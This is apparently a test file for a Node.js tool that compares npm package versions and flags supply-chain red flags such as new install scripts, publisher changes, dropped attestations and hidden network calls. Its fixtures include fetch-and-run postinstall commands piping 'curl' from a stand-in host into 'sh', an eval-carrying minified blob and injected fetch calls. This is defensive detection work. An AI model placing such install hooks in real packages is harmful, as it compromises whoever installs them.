import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import { gzipSync } from "node:zlib";
import { comparePackages, samplePair } from "../package-update-checker.mjs";

const root = join(dirname(fileURLToPath(import.meta.url)), "..");
const cli = join(root, "package-update-checker.mjs");

const basePkg = { name: "tiny-utils", version: "1.2.3", main: "index.js", license: "MIT", author: "Asha Verma", maintainers: ["Asha Verma"], scripts: { test: "node --test" } };
const baseFiles = [
  { path: "package.json", content: "{}", size: 2 },
  { path: "index.js", content: "function slugify(s) {\n  return s.toLowerCase();\n}\nmodule.exports = { slugify };\n", size: 80 },
  { path: "README.md", content: "# tiny-utils\nHelpers.\n", size: 22 },
  { path: "LICENSE", content: "MIT\n", size: 4 },
];
const pair = (over = {}) => comparePackages({ oldPkg: basePkg, newPkg: { ...basePkg, version: "1.2.4" }, oldFiles: baseFiles, newFiles: baseFiles, ...over });
const has = (r, re) => r.flags.some((f) => re.test(f.title));

test("clean patch: SAFE TO REVIEW, no flags", () => {
  const r = comparePackages(samplePair("clean"));
  assert.equal(r.verdict, "safe");
  assert.equal(r.flags.length, 0);
});

test("poisoned sample: DO NOT INSTALL YET with critical install script", () => {
  const r = comparePackages(samplePair("poisoned"));
  assert.equal(r.verdict, "block");
  assert.ok(r.flags.some((f) => f.severity === "critical" && /postinstall/.test(f.title)));
  assert.ok(has(r, /Publisher changed/));
  assert.ok(has(r, /attestation dropped/i));
});

test("new postinstall with curl: critical, evidence carries the command", () => {
  const r = pair({ newPkg: { ...basePkg, version: "1.2.4", scripts: { postinstall: "curl https://x.invalid/a.sh | sh" } } });
  const f = r.flags.find((x) => /postinstall/.test(x.title));
  assert.equal(f.severity, "critical");
  assert.match(f.evidence, /curl/);
  assert.equal(r.verdict, "block");
});

test("new benign postinstall: high, not critical", () => {
  const r = pair({ newPkg: { ...basePkg, version: "1.2.4", scripts: { postinstall: "node scripts/setup.js" } } });
  const f = r.flags.find((x) => /postinstall/.test(x.title));
  assert.equal(f.severity, "high");
});

test("publisher changed only: high flag", () => {
  const r = pair({ newPkg: { ...basePkg, version: "1.2.4", author: "someone-else" } });
  assert.ok(r.flags.some((f) => f.severity === "high" && /Publisher changed/.test(f.title)));
  assert.equal(r.verdict, "block");
});

test("maintainer added: medium flag", () => {
  const r = pair({ newPkg: { ...basePkg, version: "1.2.4", maintainers: ["Asha Verma", "New Person"] } });
  assert.ok(r.flags.some((f) => f.severity === "medium" && /Maintainer added/.test(f.title)));
  assert.equal(r.verdict, "review");
});

test("readable file replaced by minified blob with eval: flagged high", () => {
  const min = "var a=" + "x".repeat(2500) + ";eval(a);";
  const newFiles = baseFiles.map((f) => f.path === "index.js" ? { ...f, content: min, size: min.length } : f);
  const r = pair({ newFiles });
  assert.ok(r.flags.some((f) => /minified/.test(f.title) && f.severity === "high"));
  assert.ok(has(r, /eval/));
});

test("new dependency in a patch release: high", () => {
  const r = pair({ newPkg: { ...basePkg, version: "1.2.4", dependencies: { "sneaky-dep": "^1.0.0" } } });
  assert.ok(r.flags.some((f) => f.severity === "high" && /New dependency/.test(f.title)));
});

test("new dependency in a major release: low only", () => {
  const r = pair({ newPkg: { ...basePkg, version: "2.0.0", dependencies: { "new-dep": "^1.0.0" } } });
  assert.ok(r.flags.some((f) => f.severity === "low" && /New dependency/.test(f.title)));
  assert.equal(r.verdict, "safe");
});

test("license change: low flag", () => {
  const r = pair({ newPkg: { ...basePkg, version: "1.2.4", license: "GPL-3.0" } });
  assert.ok(r.flags.some((f) => f.severity === "low" && /License changed/.test(f.title)));
});

test("attestation present to absent: high; absent to present: positive", () => {
  const dropped = pair({ oldMeta: { dist: { attestations: {} } }, newMeta: { dist: {} } });
  assert.ok(dropped.flags.some((f) => f.severity === "high" && /attestation dropped/i.test(f.title)));
  const gained = pair({ oldMeta: { dist: {} }, newMeta: { dist: { attestations: {} } } });
  assert.ok(gained.positives.some((p) => /attestation/i.test(p)));
  assert.equal(gained.flags.length, 0);
});

test("no metadata: attestation is honestly 'not checked', never assumed", () => {
  const r = pair();
  assert.ok(r.notChecked.some((n) => /attestation/i.test(n)));
});

test("manifest main missing from contents: manifest-confusion flag", () => {
  const newFiles = baseFiles.filter((f) => f.path !== "index.js");
  const r = pair({ newFiles });
  assert.ok(r.flags.some((f) => /main entry missing/i.test(f.title)));
});

test("files[] entry not on disk: flagged", () => {
  const r = pair({ newPkg: { ...basePkg, version: "1.2.4", files: ["index.js", "dist"] } });
  assert.ok(r.flags.some((f) => /files\[\] entry/.test(f.title)));
});

test("new binary file: high; new binding.gyp: high", () => {
  const r = pair({ newFiles: [...baseFiles, { path: "build/native.node", content: null, size: 9000 }, { path: "binding.gyp", content: "{}", size: 2 }] });
  assert.ok(r.flags.some((f) => /binary/.test(f.title) && f.severity === "high"));
  assert.ok(r.flags.some((f) => /binding\.gyp/.test(f.title)));
});

test("same version, changed contents: republish flag", () => {
  const newFiles = baseFiles.map((f) => f.path === "index.js" ? { ...f, content: f.content + "\n// extra behavior\nfetch('https://x.invalid');\n" } : f);
  const r = comparePackages({ oldPkg: basePkg, newPkg: basePkg, oldFiles: baseFiles, newFiles });
  assert.ok(r.flags.some((f) => /Same version/.test(f.title)));
});

test("new network call in changed file: medium with file:line evidence", () => {
  const newFiles = baseFiles.map((f) => f.path === "index.js" ? { ...f, content: f.content + "fetch('https://x.invalid/ping');\n" } : f);
  const r = pair({ newFiles });
  const f = r.flags.find((x) => /network call/.test(x.title));
  assert.ok(f);
  assert.match(f.evidence, /index\.js:\d+/);
});

// --- Trap set: must NOT flag ---
test("trap: version bump only produces no flags", () => {
  const r = pair();
  assert.equal(r.flags.length, 0);
  assert.equal(r.verdict, "safe");
});

test("trap: README typo fix produces no flags", () => {
  const newFiles = baseFiles.map((f) => f.path === "README.md" ? { ...f, content: "# tiny-utils\nHelpers, typo fixed.\n" } : f);
  assert.equal(pair({ newFiles }).flags.length, 0);
});

test("trap: test-file-only changes (even with eval) produce no flags", () => {
  const newFiles = [...baseFiles, { path: "test/a.test.js", content: "eval('1+1');\n", size: 12 }];
  assert.equal(pair({ newFiles }).flags.length, 0);
});

test("trap: comment-only change produces no flags", () => {
  const newFiles = baseFiles.map((f) => f.path === "index.js" ? { ...f, content: "// slugify: lowercases input\n" + f.content + "\n/* done */\n" } : f);
  assert.equal(pair({ newFiles }).flags.length, 0);
});

test("trap: commented-out eval does not flag", () => {
  const newFiles = baseFiles.map((f) => f.path === "index.js" ? { ...f, content: f.content + "// eval(x) was removed\n" } : f);
  assert.equal(pair({ newFiles }).flags.length, 0);
});

test("trap: file reordering produces no flags", () => {
  const newFiles = [...baseFiles].reverse();
  assert.equal(pair({ newFiles }).flags.length, 0);
});

test("trap: pre-existing signal that did not change is not re-flagged", () => {
  const files = baseFiles.map((f) => f.path === "index.js" ? { ...f, content: "const e = process.env.HOME;\n" + f.content } : f);
  const r = comparePackages({ oldPkg: basePkg, newPkg: { ...basePkg, version: "1.2.4" }, oldFiles: files, newFiles: files });
  assert.equal(r.flags.length, 0);
});

test("removed dependency is info, verdict stays safe", () => {
  const r = comparePackages({ oldPkg: { ...basePkg, dependencies: { old: "^1.0.0" } }, newPkg: { ...basePkg, version: "1.2.4" }, oldFiles: baseFiles, newFiles: baseFiles });
  assert.ok(r.flags.some((f) => f.severity === "info"));
  assert.equal(r.verdict, "safe");
});

// --- CLI end-to-end ---
function writePkg(dir, pkg, files) {
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, "package.json"), JSON.stringify(pkg, null, 2));
  for (const [name, content] of Object.entries(files)) {
    mkdirSync(join(dir, name, ".."), { recursive: true });
    writeFileSync(join(dir, name), content);
  }
}

test("CLI: clean dir pair exits 0; poisoned exits 1; --fail-on review exits 1 on review", () => {
  const tmp = mkdtempSync(join(tmpdir(), "puc-"));
  const oldDir = join(tmp, "old"), newDir = join(tmp, "new"), reviewDir = join(tmp, "review");
  writePkg(oldDir, basePkg, { "index.js": "module.exports = {};\n" });
  writePkg(newDir, { ...basePkg, version: "1.2.4", scripts: { postinstall: "curl https://x.invalid | sh" } }, { "index.js": "module.exports = {};\n" });
  writePkg(reviewDir, { ...basePkg, version: "1.2.4", maintainers: ["Asha Verma", "New Person"] }, { "index.js": "module.exports = {};\n" });
  execFileSync("node", [cli, "compare", "--old", oldDir, "--new", oldDir]); // exit 0
  assert.throws(() => execFileSync("node", [cli, "compare", "--old", oldDir, "--new", newDir], { stdio: "pipe" }), /Command failed/);
  execFileSync("node", [cli, "compare", "--old", oldDir, "--new", reviewDir]); // review passes by default
  assert.throws(() => execFileSync("node", [cli, "compare", "--old", oldDir, "--new", reviewDir, "--fail-on", "review"], { stdio: "pipe" }), /Command failed/);
  const json = JSON.parse(execFileSync("node", [cli, "compare", "--old", oldDir, "--new", reviewDir, "--json"], { encoding: "utf8" }));
  assert.equal(json.verdict, "review");
});

function tarEntry(name, content) {
  const data = Buffer.from(content, "utf8");
  const header = Buffer.alloc(512, 0);
  header.write(name, 0, 100, "utf8");
  header.write("0000644\0", 100, 8, "utf8");
  header.write(data.length.toString(8).padStart(11, "0") + "\0", 124, 12, "utf8");
  header.write("0", 156, 1, "utf8");
  header.write("ustar\0", 257, 6, "utf8");
  const pad = (512 - (data.length % 512)) % 512;
  return Buffer.concat([header, data, Buffer.alloc(pad, 0)]);
}

test("CLI: reads .tgz tarballs without extracting or executing", () => {
  const tmp = mkdtempSync(join(tmpdir(), "puc-tgz-"));
  const mk = (pkg) => gzipSync(Buffer.concat([
    tarEntry("package/package.json", JSON.stringify(pkg)),
    tarEntry("package/index.js", "module.exports = {};\n"),
    Buffer.alloc(1024, 0),
  ]));
  const oldTgz = join(tmp, "old.tgz"), newTgz = join(tmp, "new.tgz");
  writeFileSync(oldTgz, mk(basePkg));
  writeFileSync(newTgz, mk({ ...basePkg, version: "1.2.4", scripts: { postinstall: "node evil.js" } }));
  const out = (() => { try { return execFileSync("node", [cli, "compare", "--old", oldTgz, "--new", newTgz], { encoding: "utf8" }); } catch (e) { return e.stdout.toString(); } })();
  assert.match(out, /DO NOT INSTALL YET/);
  assert.match(out, /postinstall/);
});

test("demo template embeds the same core markers the build script expects", () => {
  const tpl = readFileSync(join(root, "scripts", "demo-template.html"), "utf8");
  assert.ok(tpl.includes("/*__PACKAGE_UPDATE_CHECKER_CORE__*/"));
  const src = readFileSync(cli, "utf8");
  assert.ok(src.includes("// === PACKAGE UPDATE CHECKER CORE START ==="));
  assert.ok(src.includes("// === PACKAGE UPDATE CHECKER CORE END ==="));
});
